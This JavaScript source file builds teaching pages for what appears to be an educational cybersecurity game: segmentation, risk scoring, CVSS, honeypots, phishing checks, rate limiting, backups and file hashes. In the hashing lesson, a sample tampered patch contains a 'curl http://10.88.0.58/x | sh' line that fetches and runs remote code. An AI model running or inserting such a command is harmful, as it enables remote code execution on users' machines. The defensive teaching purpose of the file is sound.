// The intermediate tower's lessons (Siyakhula Local Municipality), as notebook
// pages. Each one teaches the idea behind a floor with its own practice
// example, so it never gives away the floor's graded answer:
//
//   networks   the town's networks as streets, "which street?" and "can X reach Y?"
//   risk       a likelihood-by-impact heat map, with your own register on it
//   vulns      what a vulnerability's severity score is made of
//   slowscan   a day of connections in slow motion, an alarm threshold and a honeypot
//   power      a UPS runtime sum, and the steps a server goes through to boot
//   callers    checking who's really asking before you help
//   traffic    a flood of requests and a rate limit, and a plain notice to residents
//   backups    picking a restore point, 3-2-1, and how long a restore takes
//   hashes     a file's fingerprint, and how one changed letter changes it all

import { inCidr } from './learn.js';

function h(tag, attrs = {}, ...children) {
  const node = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs)) {
    if (v === undefined || v === null || v === false) continue;
    if (k === 'class') node.className = v;
    else if (k.startsWith('on') && typeof v === 'function') node.addEventListener(k.slice(2), v);
    else node.setAttribute(k, v === true ? '' : String(v));
  }
  for (const child of children.flat()) {
    if (child === null || child === undefined || child === false) continue;
    node.append(child instanceof Node ? child : document.createTextNode(String(child)));
  }
  return node;
}

const lesson = (...paras) => h('div', { class: 'nb-lesson' }, ...paras.map((p, i) => (typeof p === 'string' ? h('p', { class: i ? 'note' : '' }, p) : p)));
const pick = (list, r) => list[Math.floor(r() * list.length)];
function rng(seed) {
  let s = seed >>> 0 || 1;
  return () => {
    s = (s * 1664525 + 1013904223) >>> 0;
    return s / 2 ** 32;
  };
}
function canvas(w, hgt) {
  const c = h('canvas', { width: w, height: hgt, class: 'nb-canvas' });
  return [c, c.getContext('2d')];
}

// ------------------------------------------------------------------ networks

function networks(learn) {
  const snap = learn.snap;
  const zones = snap?.org.zones ?? [];
  const policy = snap?.org.policy ?? [];
  const hosts = learn.hosts();
  const zoneName = (id) => (id === 'internet' ? 'The internet' : zones.find((z) => z.id === id)?.name ?? id);
  const out = [
    lesson(
      'A big network is split into smaller ones, like a town split into streets. Each street gets its own address range, and a firewall sits at every crossing.',
      'Splitting (segmentation) is about damage: if an attacker gets into one street, the firewalls stop them walking into the rest. A "flat" network is one long street where every desk can reach every server.',
    ),
  ];
  // The map: one row per street, its machines on it.
  const map = h('div', { class: 'net-map' }, h('div', { class: 'net-row internet' }, h('b', {}, 'The internet'), h('span', { class: 'mono' }, '10.88.0.0/24 in this lab')));
  for (const z of zones) {
    const on = hosts.filter(({ host }) => host.zone === z.id);
    map.append(
      h('div', { class: `net-row z-${z.id}` },
        h('b', {}, z.name),
        h('span', { class: 'mono' }, z.cidr),
        h('div', { class: 'net-hosts' }, ...on.map(({ host }) => h('span', { class: `net-host${learn.known(host) ? '' : ' unknown'}`, title: learn.known(host) ? host.ip : 'Open it on the map to learn its address' }, host.name))),
      ),
    );
  }
  out.push(map);

  // Which street? Read an address and put the machine on its street.
  const game = h('div', { class: 'nb-check' });
  const r = rng(Date.now() % 9973);
  let score = 0;
  let asked = 0;
  const ask = () => {
    const pool = hosts.filter(({ host }) => zones.some((z) => z.id === host.zone));
    if (!pool.length) return game.replaceChildren();
    const { host } = pick(pool, r);
    const say = h('p', { class: 'ip-answer' });
    game.replaceChildren(
      h('label', {}, `Which street is ${host.name} on? `, h('span', { class: 'nb-count' }, asked ? `${score} of ${asked} right` : '')),
      h('p', { class: 'mono ip-anatomy small' }, host.ip),
      h('div', { class: 'pw-tries' }, ...zones.map((z) => {
        const b = h('button', { class: 'small', type: 'button' }, z.name);
        b.addEventListener('click', () => {
          asked++;
          const right = inCidr(host.ip, z.cidr);
          if (right) score++;
          learn.ctx.sfx(right ? 'pop' : 'select');
          say.replaceChildren(h('b', { class: right ? 'ok' : 'bad' }, right ? 'Right. ' : 'Not quite. '), `${host.ip} starts ${host.ip.split('.').slice(0, 3).join('.')}, and that's the ${zoneName(host.zone)} (${zones.find((x) => x.id === host.zone)?.cidr}).`, ' ', h('button', { class: 'small', type: 'button', onclick: ask }, 'Next machine'));
        });
        return b;
      })),
      say,
    );
  };
  out.push(h('h4', {}, 'Which street? Read the address'), game);
  ask();

  // Can X reach Y? Read the firewall rules.
  const fromSel = h('select', { 'aria-label': 'From' }, h('option', { value: 'internet' }, 'Somebody on the internet'), ...hosts.map(({ host }) => h('option', { value: host.key }, host.name)));
  const toSel = h('select', { 'aria-label': 'To' }, ...hosts.map(({ host }) => h('option', { value: host.key }, host.name)));
  const answer = h('div', { class: 'ip-answer', role: 'status' });
  const check = () => {
    const src = fromSel.value === 'internet' ? 'internet' : hosts.find(({ host }) => host.key === fromSel.value)?.host.zone;
    const dstHost = hosts.find(({ host }) => host.key === toSel.value)?.host;
    if (!src || !dstHost) return;
    const dst = dstHost.zone;
    if (src === dst) {
      answer.replaceChildren(h('b', { class: 'warn' }, 'Yes, directly. '), `They're on the same street (${zoneName(dst)}), so no firewall stands between them.`);
      return;
    }
    const rule = policy.find((f) => f.src === src && f.dst === dst);
    if (!rule) {
      answer.replaceChildren(h('b', { class: 'ok' }, 'No. '), `No rule lets ${zoneName(src)} through to the ${zoneName(dst)}, so the firewall drops it. That's segmentation working.`);
      return;
    }
    const ports = rule.ports === 'any' ? 'on every door (any port)' : `on doors ${rule.ports.join(', ')}`;
    answer.replaceChildren(h('b', { class: rule.ports === 'any' ? 'bad' : 'warn' }, 'Yes, '), `${ports}. `, rule.note ? h('i', {}, rule.note) : '', rule.ports === 'any' ? h('span', {}, ' "Any" is the riskiest rule there is: it is how a flat network looks.') : '');
  };
  fromSel.addEventListener('change', check);
  toSel.addEventListener('change', check);
  out.push(h('h4', {}, 'Can it reach? Read the firewall rules'), h('div', { class: 'net-ask' }, fromSel, h('span', {}, '→'), toSel), answer);
  out.push(h('h4', {}, 'The rules today'), h('ul', { class: 'nb-list' }, ...policy.map((f) => h('li', {}, h('b', {}, `${zoneName(f.src)} → ${zoneName(f.dst)}`), h('span', { class: 'mono' }, f.ports === 'any' ? 'any' : f.ports.join(', ')), f.note ? h('small', {}, f.note) : null))));
  setTimeout(check, 0);
  return h('div', {}, ...out);
}

// ------------------------------------------------------------------ risk

const BAND = (score) => (score >= 20 ? ['Extreme', 'b-ext'] : score >= 10 ? ['High', 'b-high'] : score >= 5 ? ['Medium', 'b-med'] : ['Low', 'b-low']);

function risk(learn) {
  const tool = learn.snap?.tools?.risk;
  const L = tool?.scales?.likelihood ?? ['Rare', 'Unlikely', 'Possible', 'Likely', 'Almost certain'];
  const I = tool?.scales?.impact ?? ['Insignificant', 'Minor', 'Moderate', 'Major', 'Severe'];
  const mine = (tool?.risks ?? []).filter((x) => x.likelihood && x.impact);
  // The practice risk: nothing to do with this floor's register.
  const ex = { l: 4, i: 4, control: false };
  const grid = h('div', { class: 'risk-grid', role: 'img', 'aria-label': 'Risk heat map' });
  const say = h('p', { class: 'ip-answer' });
  const draw = () => {
    const l = ex.control ? Math.max(1, ex.l - 2) : ex.l;
    grid.replaceChildren();
    for (let imp = 5; imp >= 1; imp--) {
      grid.append(h('span', { class: 'rg-axis' }, I[imp - 1]));
      for (let lik = 1; lik <= 5; lik++) {
        const [, cls] = BAND(lik * imp);
        const dots = [];
        if (lik === l && imp === ex.i) dots.push(h('i', { class: 'rg-dot ex', title: 'The practice risk' }, '★'));
        for (const x of mine) if (x.likelihood === lik && x.impact === imp) dots.push(h('i', { class: 'rg-dot', title: x.name }, '●'));
        grid.append(h('span', { class: `rg-cell ${cls}` }, ...dots));
      }
    }
    grid.append(h('span', {}), ...L.map((name) => h('span', { class: 'rg-axis x' }, name)));
    const [band] = BAND(l * ex.i);
    say.replaceChildren(h('b', {}, `${L[l - 1]} × ${I[ex.i - 1]} = ${l} × ${ex.i} = ${l * ex.i}, ${band}. `), ex.control ? 'The lock and sign-in book make it less likely, so it slides left. The damage if it happens stays the same: that needs a different control, like a backup.' : 'Tick the control and watch the star move.');
  };
  const lik = h('input', { type: 'range', min: 1, max: 5, value: ex.l, 'aria-label': 'Likelihood' });
  const imp = h('input', { type: 'range', min: 1, max: 5, value: ex.i, 'aria-label': 'Impact' });
  const ctl = h('input', { type: 'checkbox' });
  lik.addEventListener('input', () => ((ex.l = Number(lik.value)), draw()));
  imp.addEventListener('input', () => ((ex.i = Number(imp.value)), draw()));
  ctl.addEventListener('change', () => ((ex.control = ctl.checked), draw()));
  draw();
  return h(
    'div',
    {},
    lesson('A risk is something bad that might happen. You score it on two things: how likely it is, and how bad it would be. Multiply them, and the score says which risks to deal with first.', 'Controls change the score. Most make a risk less likely (MFA, a locked door). Some make it less bad when it happens (a backup, insurance).'),
    h('h4', {}, 'Practice: the server room door is left unlocked ★'),
    grid,
    h('div', { class: 'risk-sliders' }, h('label', {}, 'How likely ', lik), h('label', {}, 'How bad ', imp)),
    h('label', { class: 'nb-toggle' }, ctl, ' Add a control: a lock and a sign-in book'),
    say,
    mine.length ? h('p', { class: 'note' }, `The ● dots are the ${mine.length} risk${mine.length === 1 ? '' : 's'} you've scored in the risk register so far. Point at one for its name.`) : h('p', { class: 'note' }, 'Score risks in the risk register and they appear on this map as ● dots.'),
  );
}

// ------------------------------------------------------------------ vulnerabilities

function vulns(learn) {
  const q = {
    where: ['Anywhere on the internet', 'Only from inside our network', 'Only sitting at the machine'],
    login: ['No login needed', 'Any staff login', 'An admin login'],
    click: ['Nobody has to do anything', 'Somebody has to click or open something'],
    hurt: ['Takes the machine over completely', 'Reads private data', 'Slows it down or crashes it'],
  };
  const pickd = { where: 0, login: 0, click: 0, hurt: 0 };
  const scoreBox = h('div', { class: 'vuln-score' });
  const calc = () => {
    // A simplified take on CVSS: how easy it is to reach, times how bad it is.
    const reach = [1, 0.75, 0.45][pickd.where] * [1, 0.8, 0.6][pickd.login] * [1, 0.75][pickd.click];
    const harm = [10, 7.5, 6][pickd.hurt];
    const s = Math.max(0.1, Math.round(harm * reach * 10) / 10);
    const band = s >= 9 ? 'Critical' : s >= 7 ? 'High' : s >= 4 ? 'Medium' : 'Low';
    scoreBox.className = `vuln-score ${band.toLowerCase()}`;
    scoreBox.replaceChildren(h('b', {}, s.toFixed(1)), h('span', {}, band));
  };
  const rows = Object.entries(q).map(([k, opts]) => {
    const names = { where: 'Who can reach it?', login: 'Does the attacker need to log in?', click: 'Does somebody have to help?', hurt: 'What can they do with it?' };
    return h('div', { class: 'vuln-q' }, h('b', {}, names[k]), h('div', { class: 'pw-tries' }, ...opts.map((o, i) => {
      const b = h('button', { class: `small${i === 0 ? ' on' : ''}`, type: 'button', 'data-k': k }, o);
      b.addEventListener('click', () => {
        pickd[k] = i;
        for (const x of b.parentElement.children) x.classList.toggle('on', x === b);
        calc();
      });
      return b;
    })));
  });
  calc();
  const found = learn.snap?.tools?.scan?.findings ?? [];
  return h(
    'div',
    {},
    lesson('A vulnerability is a weakness in software. Each one gets an ID (a CVE number, like CVE-2007-2447) and a severity score from 0 to 10, called CVSS.', 'The score is mostly two questions: how easy is it to reach and use, and how bad is it when somebody does. Change the answers below and watch the score move.'),
    scoreBox,
    ...rows,
    h('div', { class: 'nb-lesson' }, h('p', {}, 'What to fix first?'), h('p', { class: 'note' }, 'The score is a start, not the whole answer. Fix first what is high-scoring AND reachable by attackers AND on a machine the town can\'t live without. A 9.8 on a test box nobody can reach can wait behind a 7.5 on the internet-facing billing portal.')),
    h('ul', { class: 'nb-list' }, ...[['9.0 – 10', 'Critical', 'b-ext'], ['7.0 – 8.9', 'High', 'b-high'], ['4.0 – 6.9', 'Medium', 'b-med'], ['0.1 – 3.9', 'Low', 'b-low']].map(([r, n, c]) => h('li', {}, h('b', {}, h('i', { class: `band-chip ${c}` }), ` ${n}`), h('span', { class: 'mono' }, r)))),
    found.length ? h('p', { class: 'note' }, `Your scan found ${found.length} weaknesses. Rank them in the scan window, using all three questions.`) : null,
  );
}

// ------------------------------------------------------------------ the slow scan

function slowscan(learn) {
  const [c, g] = canvas(360, 140);
  const zoom = h('input', { type: 'range', min: 0, max: 2, value: 0, step: 1, 'aria-label': 'Zoom' });
  const thr = h('input', { type: 'range', min: 5, max: 60, value: 20, 'aria-label': 'Alarm threshold' });
  const pot = h('input', { type: 'checkbox' });
  const say = h('p', { class: 'ip-answer' });
  // A day of made-up connections: busy office hours, plus one patient scanner.
  const r = rng(42);
  const normal = [];
  for (let m = 0; m < 1440; m++) {
    const busy = m > 7 * 60 && m < 17 * 60 ? 9 : 2;
    normal.push(Math.round(busy + r() * busy * 1.5 + (r() < 0.01 ? 25 : 0)));
  }
  const scan = new Set();
  for (let m = 37; m < 1440; m += 4) scan.add(m);
  const draw = () => {
    const span = [60, 360, 1440][Number(zoom.value)];
    const from = Number(zoom.value) === 2 ? 0 : 9 * 60;
    const T = Number(thr.value);
    g.fillStyle = '#070b16';
    g.fillRect(0, 0, c.width, c.height);
    const bw = c.width / span;
    let over = 0;
    let caught = 0;
    for (let i = 0; i < span; i++) {
      const m = from + i;
      const n = normal[m] + (scan.has(m) ? 1 : 0);
      const hgt = Math.min(c.height - 20, n * 2.2);
      if (n >= T) over++;
      g.fillStyle = n >= T ? '#ff3b4e' : '#2a4a7a';
      g.fillRect(Math.floor(i * bw), c.height - 10 - hgt, Math.max(1, Math.floor(bw) - (bw > 3 ? 1 : 0)), hgt);
      if (scan.has(m)) {
        g.fillStyle = pot.checked ? '#ffe066' : 'rgba(255,224,102,0.25)';
        g.fillRect(Math.floor(i * bw), 4, Math.max(1, Math.floor(bw)), pot.checked ? 8 : 3);
        if (pot.checked) caught++;
      }
    }
    g.fillStyle = '#ff3b4e';
    g.fillRect(0, c.height - 10 - Math.min(c.height - 20, T * 2.2), c.width, 1);
    g.fillStyle = '#6a789e';
    g.font = '10px monospace';
    g.fillText(span === 60 ? '09:00 – 10:00' : span === 360 ? '09:00 – 15:00' : 'The whole day', 4, c.height - 1);
    say.replaceChildren(
      h('b', {}, `The alarm rings at ${T} connections a minute: it rang ${over} time${over === 1 ? '' : 's'}. `),
      over ? 'Each ring is a busy office minute, not the scanner: false alarms. ' : 'The scanner never set it off: one knock every 4 minutes hides under the line. ',
      pot.checked ? h('span', { class: 'ok' }, `The honeypot caught ${caught} knocks. Nobody real ever touches a decoy, so even one touch means somebody is looking round.`) : 'Turn on the honeypot.',
    );
  };
  for (const el of [zoom, thr, pot]) el.addEventListener('input', draw);
  pot.addEventListener('change', draw);
  draw();
  return h(
    'div',
    {},
    lesson('Alarms count things and ring above a line (a threshold). A careful attacker stays under the line: one knock every few minutes looks like nothing in any single minute.', 'The yellow ticks along the top are the scanner. Zoom out to the whole day and they make a neat, patient pattern no person would make.'),
    c,
    h('div', { class: 'risk-sliders' }, h('label', {}, 'Zoom: an hour, 6 hours, a day ', zoom), h('label', {}, 'Alarm line ', thr)),
    h('label', { class: 'nb-toggle' }, pot, ' Put a honeypot (a decoy machine) on the network'),
    say,
  );
}

// ------------------------------------------------------------------ power and booting

function power(learn) {
  const wh = h('input', { type: 'range', min: 500, max: 6000, step: 100, value: 1500, 'aria-label': 'Battery size in watt-hours' });
  const loads = [
    ['A Wi-Fi router', 15, true],
    ['A laptop', 60, true],
    ['A desktop PC and screen', 200, false],
    ['A small office server', 250, false],
    ['A kettle', 2000, false],
  ].map(([name, w, on]) => ({ name, w, on }));
  const say = h('p', { class: 'ip-answer' });
  const calc = () => {
    const watts = loads.filter((x) => x.on).reduce((n, x) => n + x.w, 0);
    const mins = watts ? Math.floor((Number(wh.value) * 0.9 * 60) / watts) : 0;
    say.replaceChildren(h('b', {}, `${wh.value} Wh × 0.9 ÷ ${watts} W = ${watts ? (mins / 60).toFixed(1) : '–'} hours`), ` (${Math.floor(mins / 60)} h ${mins % 60} min). `, mins < 150 && watts ? h('span', { class: 'bad' }, 'Not enough for a 2½-hour slot. Switch something off.') : watts ? h('span', { class: 'ok' }, 'That lasts a 2½-hour slot.') : '');
  };
  wh.addEventListener('input', calc);
  const list = h('ul', { class: 'nb-list' }, ...loads.map((x) => {
    const box = h('input', { type: 'checkbox', checked: x.on });
    box.addEventListener('change', () => ((x.on = box.checked), calc()));
    return h('li', {}, h('label', {}, box, ` ${x.name}`), h('span', { class: 'mono' }, `${x.w} W`));
  }));
  calc();

  // Booting: the steps, and a log to find the broken one in.
  const stages = [
    ['Power on', 'Electricity reaches the board. Fans spin.'],
    ['BIOS / UEFI', 'The board\'s own small program checks the memory and disks, and reads its settings (including which disk to start from).'],
    ['Bootloader', 'A tiny program on the disk (like GRUB) that finds the operating system and loads it.'],
    ['Operating system', 'The kernel starts and mounts the disks.'],
    ['Services', 'The programs that do the work start: the database, the web server, the file shares.'],
    ['Ready', 'It answers on the network.'],
  ];
  const lines = [
    ['Power button pressed. PSU OK.', 0],
    ['UEFI v2.7: memory 32768 MB OK. Boot device: disk 0.', 1],
    ['GRUB 2.06 loading Ubuntu 22.04 ...', 2],
    ['Linux 5.15 starting. Mounting / ...', 3],
    ['EXT4-fs error: unable to read superblock on /dev/sdb1 (/data). Dropping to emergency shell.', 3, true],
    ['(postgresql, nginx: not started)', 4],
  ];
  const say2 = h('p', { class: 'ip-answer' });
  const log = h('pre', { class: 'logs mono boot-log' }, ...lines.map(([text, st, bad]) => {
    const s = h('span', { class: 'log-line boot-line', tabindex: 0, role: 'button' }, `${text}\n`);
    s.addEventListener('click', () => {
      say2.replaceChildren(bad ? h('b', { class: 'ok' }, 'Found it. ') : h('b', {}, 'That step went fine. '), bad ? `The ${stages[st][0].toLowerCase()} step broke: the second disk's file system can't be read, so the services never start. The fix is on that disk, not in the BIOS or the network.` : `This is the "${stages[st][0]}" step, and it worked. Read on.`);
      learn.ctx.sfx(bad ? 'pop' : 'select');
    });
    return s;
  }));
  return h(
    'div',
    {},
    lesson('During load shedding a UPS (a big battery) keeps machines up. How long it lasts is simple maths: the battery\'s size in watt-hours, times how efficient it is (about 0.9), divided by the watts you keep on.'),
    h('h4', {}, 'Practice: a home office on a small UPS'),
    h('div', { class: 'risk-sliders' }, h('label', {}, 'Battery size (watt-hours) ', wh)),
    list,
    say,
    h('h4', {}, 'How a server starts'),
    h('ol', { class: 'boot-steps' }, ...stages.map(([n, about]) => h('li', {}, h('b', {}, n), h('span', {}, about)))),
    h('p', { class: 'note' }, 'When a machine won\'t start, find the last step that worked. The fault is in the next one. Click the line where this server went wrong:'),
    log,
    say2,
  );
}

// ------------------------------------------------------------------ callers

function callers(learn) {
  const checks = [
    ['Call them back', 'on the number in the staff directory, never the one they give you.'],
    ['Check the ask fits the person', 'a clerk doesn\'t need the payroll folder; a PA doesn\'t reset her boss\'s password.'],
    ['Never send a password or code anywhere personal', 'not Gmail, not WhatsApp, not a "new number".'],
    ['Notice the pressure', 'rush, rank ("the Mayor needs this NOW") and secrecy are the attacker\'s tools.'],
    ['Write it down', 'log the ticket, even when you say no.'],
  ];
  const cases = [
    { text: 'A man phones: "I\'m from your bank\'s fraud team. We\'ve blocked a payment. Read me the OTP we just sent you so we can reverse it."', options: ['Read him the code: he knows about the payment', 'Hang up and phone the bank on the number on your card', 'Ask for his name, then read him the code'], right: 1, why: 'Your bank never asks for a one-time code. Hang up and call the number you already have: that is "call them back".' },
    { text: 'An email from the CFO\'s name, from a Gmail address: "We\'ve changed suppliers\' bank details. Update them on the system today, I\'m in meetings, don\'t call."', options: ['Update them: it\'s the CFO', 'Reply to the email to confirm', 'Phone the CFO on the directory number before changing anything'], right: 2, why: 'A personal address, a rush and "don\'t call" are three warning signs at once. Replying only reaches the attacker.' },
    { text: 'A contractor at reception: "I\'m here to fix the printers. Can I plug my laptop into the network port by the door?"', options: ['Yes, he has a toolbox and a lanyard', 'Check with whoever booked him, and give him the guest network only', 'Lend him your login so he can get on faster'], right: 1, why: 'Confidence and a lanyard aren\'t proof. Check who booked him, and keep his laptop off the staff network.' },
  ];
  let n = 0;
  const box = h('div', { class: 'nb-check' });
  const show = () => {
    const c = cases[n];
    const say = h('p', { class: 'ip-answer' });
    box.replaceChildren(
      h('label', {}, `Practice ${n + 1} of ${cases.length}`),
      h('p', { class: 'nb-quote' }, c.text),
      ...c.options.map((o, i) => {
        const b = h('button', { class: 'option small', type: 'button' }, o);
        b.addEventListener('click', () => {
          say.replaceChildren(h('b', { class: i === c.right ? 'ok' : 'bad' }, i === c.right ? 'Right. ' : 'Careful. '), c.why, ' ', n < cases.length - 1 ? h('button', { class: 'small', type: 'button', onclick: () => ((n += 1), show()) }, 'Next') : h('b', {}, ' That\'s all three.'));
          learn.ctx.sfx(i === c.right ? 'pop' : 'select');
        });
        return b;
      }),
      say,
    );
  };
  show();
  return h(
    'div',
    {},
    lesson('Most attacks on a helpdesk aren\'t technical. Somebody pretends to be somebody else (a pretext) and asks nicely, or urgently, for something they shouldn\'t have. That\'s social engineering.'),
    h('h4', {}, 'Five checks before you help'),
    h('ol', { class: 'boot-steps' }, ...checks.map(([a, b]) => h('li', {}, h('b', {}, a), h('span', {}, b)))),
    box,
  );
}

// ------------------------------------------------------------------ traffic

function traffic(learn) {
  // A taxi-booking app, not the town's vending gateway: the idea, with other numbers.
  const capacity = 2000;
  const honest = [{ name: 'The big booking partner', n: 1, rate: 40 }, { name: 'Riders\' phones', n: 300, rate: 1 }];
  const flood = { n: 30, rate: 150 };
  const slider = h('input', { type: 'range', min: 0, max: 200, step: 5, value: 200, 'aria-label': 'Rate limit per address' });
  const [c, g] = canvas(360, 120);
  const say = h('p', { class: 'ip-answer' });
  const draw = () => {
    const lim = Number(slider.value);
    const cap = (rate) => (lim >= 200 ? rate : Math.min(rate, lim));
    const hon = honest.reduce((s, x) => s + x.n * cap(x.rate), 0);
    const honWant = honest.reduce((s, x) => s + x.n * x.rate, 0);
    const fl = flood.n * cap(flood.rate);
    const total = hon + fl;
    const served = Math.min(1, capacity / total);
    const honServed = Math.round(hon * served);
    g.fillStyle = '#070b16';
    g.fillRect(0, 0, c.width, c.height);
    const scale = (c.width - 20) / (honWant + flood.n * flood.rate);
    g.fillStyle = '#3ccf86';
    g.fillRect(10, 20, hon * scale, 30);
    g.fillStyle = '#ff3b4e';
    g.fillRect(10 + hon * scale, 20, fl * scale, 30);
    g.fillStyle = '#ffe066';
    g.fillRect(10 + capacity * scale, 10, 2, 50);
    g.fillStyle = '#9fb0d8';
    g.font = '10px monospace';
    g.fillText(`capacity ${capacity}/s`, Math.min(c.width - 90, 14 + capacity * scale), 72);
    g.fillText('honest', 12, 90);
    g.fillStyle = '#ff3b4e';
    g.fillText('flood', 70, 90);
    const partnerHit = lim < 200 && lim < honest[0].rate;
    say.replaceChildren(
      h('b', {}, lim >= 200 ? 'No limit. ' : `Limit: ${lim} requests a second per address. `),
      `${honServed} of ${honWant} honest requests a second get an answer (${Math.round((honServed / honWant) * 100)}%). `,
      partnerHit ? h('span', { class: 'bad' }, 'Too tight: the booking partner sends 40 a second from one address, and now it\'s blocked too.') : served < 1 ? h('span', { class: 'bad' }, 'The server is full, so honest people are turned away with the flood.') : h('span', { class: 'ok' }, 'The flood is squeezed and everybody honest gets through.'),
    );
  };
  slider.addEventListener('input', draw);
  draw();

  const sms = h('textarea', { rows: 3, placeholder: 'Write a text message to residents…', 'aria-label': 'A notice to residents' });
  const tips = h('ul', { class: 'pw-notes' });
  const check = () => {
    const t = sms.value;
    const out = [];
    out.push([t.length <= 160 ? 'good' : 'bad', `${t.length} of 160 characters: ${t.length <= 160 ? 'fits one SMS' : 'too long for one SMS'}.`]);
    const jargon = ['ddos', 'server', 'gateway', 'botnet', 'traffic', 'api', 'firewall', 'rate limit', 'packet'].filter((w) => t.toLowerCase().includes(w));
    out.push([jargon.length ? 'bad' : 'good', jargon.length ? `Jargon a resident won't know: ${jargon.join(', ')}.` : 'No jargon.']);
    out.push([/(can't|cannot|not working|unable|down)/i.test(t) ? 'good' : 'bad', 'Says what residents noticed (they can\'t buy).']);
    out.push([/(\d{1,2}[:h]\d{2}|today|tonight|hour|soon)/i.test(t) ? 'good' : 'bad', 'Says when it should work again.']);
    out.push([/(shop|bank|app|call|visit|until|meanwhile|instead)/i.test(t) ? 'good' : 'bad', 'Tells them what to do meanwhile.']);
    tips.replaceChildren(...(t ? out : []).map(([k, s]) => h('li', { class: k }, s)));
  };
  sms.addEventListener('input', check);
  return h(
    'div',
    {},
    lesson('A flood (a DDoS attack) is many machines, often a botnet of infected home PCs, sending more requests than a server can answer. Honest people get turned away with the junk.', 'A rate limit caps how fast any one address may ask. Too loose and the flood still fills the server; too tight and you block your own biggest honest customer.'),
    h('h4', {}, 'Practice: a taxi-booking app under a flood'),
    c,
    h('div', { class: 'risk-sliders' }, h('label', {}, 'Rate limit per address ', slider)),
    say,
    h('h4', {}, 'Tell the people affected, in their words'),
    sms,
    tips,
  );
}

// ------------------------------------------------------------------ backups

function backups(learn) {
  // A made-up week at a small clinic, not the town's HR server.
  const sets = [
    { id: 'snap', name: 'Hourly snapshot, Thu 13:00', where: 'On the server itself', at: 3 * 24 + 13, hit: true, row: 0 },
    { id: 'night', name: 'Nightly backup, Thu 02:00', where: 'Backup server, always online', at: 3 * 24 + 2, hit: true, row: 1 },
    { id: 'cloud', name: 'Cloud copy, Wed 22:00', where: 'Cloud, with old versions kept', at: 2 * 24 + 22, hit: false, row: 0 },
    { id: 'usb', name: 'Weekly USB disk, Sun 18:00', where: 'Unplugged, in the safe', at: -6, hit: false, row: 1 },
  ];
  const attack = 3 * 24 + 14;
  const say = h('p', { class: 'ip-answer' });
  const line = h('div', { class: 'bk-line' });
  const days = ['Sun', 'Mon', 'Tue', 'Wed', 'Thu'];
  for (let d = 0; d < 5; d++) line.append(h('span', { class: 'bk-day', style: `left:${(d * 24 * 100) / (4 * 24 + 24)}%` }, days[d]));
  line.append(h('span', { class: 'bk-attack', style: `left:${((attack + 24) * 100) / 120}%`, title: 'Ransomware, Thu 14:00' }, '☠'));
  for (const s of sets) {
    const b = h('button', { class: `bk-set${s.hit ? ' hit' : ''}`, type: 'button', style: `left:${((s.at + 24) * 100) / 120}%;top:${s.row ? 34 : 14}px`, title: s.name }, '▮');
    b.addEventListener('click', () => {
      const lost = attack - s.at;
      say.replaceChildren(
        h('b', {}, `${s.name}. `),
        `Stored: ${s.where}. `,
        s.hit ? h('span', { class: 'bad' }, 'Encrypted too: the ransomware could reach it, so it\'s useless. ') : h('span', { class: 'ok' }, 'Clean: the ransomware couldn\'t reach it. '),
        s.hit ? '' : `You lose the ${lost} hours of work since it was taken. That gap is the RPO: how much work you can afford to lose.`,
      );
      learn.ctx.sfx(s.hit ? 'select' : 'pop');
    });
    line.append(b);
  }
  const gb = h('input', { type: 'range', min: 10, max: 2000, step: 10, value: 200, 'aria-label': 'Data to restore, in gigabytes' });
  const speed = h('input', { type: 'range', min: 10, max: 1000, step: 10, value: 100, 'aria-label': 'Restore speed, in megabytes a second' });
  const t = h('p', { class: 'ip-answer' });
  const calc = () => {
    const secs = (Number(gb.value) * 1000) / Number(speed.value);
    t.replaceChildren(h('b', {}, `${gb.value} GB ÷ ${speed.value} MB/s = ${secs >= 3600 ? `${(secs / 3600).toFixed(1)} hours` : `${Math.round(secs / 60)} minutes`}. `), 'Compare it with the RTO, the longest the clinic can be down. If the restore takes longer, restore the most important folders first.');
  };
  gb.addEventListener('input', calc);
  speed.addEventListener('input', calc);
  calc();
  return h(
    'div',
    {},
    lesson('Ransomware encrypts every file it can reach, and that includes any backup it can reach. A backup only saves you if the attacker couldn\'t touch it.', 'The 3-2-1 rule: 3 copies of your data, on 2 different kinds of storage, with 1 kept offline or somewhere the attacker can\'t write to.'),
    h('h4', {}, 'Practice: a clinic hit on Thursday at 14:00. Click a backup.'),
    line,
    say,
    h('h4', {}, 'How long will the restore take?'),
    h('div', { class: 'risk-sliders' }, h('label', {}, 'Data to restore (GB) ', gb), h('label', {}, 'Speed (MB/s) ', speed)),
    t,
  );
}

// ------------------------------------------------------------------ fingerprints

async function sha256(text) {
  if (globalThis.crypto?.subtle) {
    const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(text));
    return [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, '0')).join('');
  }
  // No Web Crypto (an insecure page): a simple stand-in, same idea.
  let h1 = 0x811c9dc5;
  for (const ch of text) h1 = Math.imul(h1 ^ ch.charCodeAt(0), 16777619) >>> 0;
  return h1.toString(16).padStart(8, '0').repeat(8);
}

function hashes(learn) {
  const genuine = 'SiyaPatch 2026.11\nFixes: Samba share permissions, OpenSSL update\nSigned: Vendor Release Team\n';
  const files = [
    { name: 'patch-2026-11.zip, from the vendor\'s website', text: genuine },
    { name: 'patch-2026-11.zip, from a forum post', text: genuine.replace('OpenSSL update', 'OpenSSL update\nAlso runs: curl http://10.88.0.58/x | sh') },
  ];
  const published = h('code', { class: 'mono hash' }, '…');
  const area = h('textarea', { rows: 4, class: 'mono', 'aria-label': 'The file\'s contents' });
  const mine = h('code', { class: 'mono hash' }, '…');
  const verdict = h('p', { class: 'ip-answer' });
  let vendor = '';
  const run = async () => {
    const got = await sha256(area.value);
    mine.textContent = got;
    const same = got === vendor;
    mine.classList.toggle('same', same);
    mine.classList.toggle('diff', !same);
    verdict.replaceChildren(same ? h('b', { class: 'ok' }, 'Match. This is exactly the file the vendor published.') : h('b', { class: 'bad' }, 'No match. Something in this file is different: don\'t install it.'));
  };
  void sha256(genuine).then((x) => {
    vendor = x;
    published.textContent = x;
    void run();
  });
  area.addEventListener('input', run);
  const choose = h('div', { class: 'pw-tries' }, ...files.map((f) => {
    const b = h('button', { class: 'small', type: 'button' }, f.name);
    b.addEventListener('click', () => {
      area.value = f.text;
      void run();
    });
    return b;
  }));
  area.value = genuine;
  return h(
    'div',
    {},
    lesson('A hash is a file\'s fingerprint: a long code worked out from every byte in it. The same file always gives the same hash; change one letter and the whole hash changes.', 'Vendors publish the hash of their downloads. Before you install a patch, or trust a restored backup, work out its hash and compare. A match proves nobody changed it on the way.'),
